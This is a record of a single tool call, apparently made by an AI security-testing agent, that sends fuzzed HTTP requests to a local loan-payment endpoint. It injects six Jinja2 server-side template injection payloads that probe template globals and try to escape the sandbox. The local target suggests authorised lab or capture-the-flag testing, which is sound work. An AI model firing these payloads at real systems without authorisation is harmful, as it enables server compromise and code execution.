# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg"},"max-requests":6,"query":{"payment":"100","principal":"{{params::row(v1)}}","term":"60"},"url":"http://127.0.0.1:32859/total_loan_payments","variables":{"v1":["{%print(lipsum|attr('open'))%}","{%print(cycler|attr('__init__')|attr('__globals__'))|length%}","{%print(get_flashed_messages|attr('__globals__'))|length%}","{%print(namespace|attr('__init__')|attr('__globals__'))|length%}","{%print(lipsum|attr('attr'))%}","{%print(url_for|attr('__globals__'))|length%}"]}},"identifier":"ssti_globals_escape3"}
```

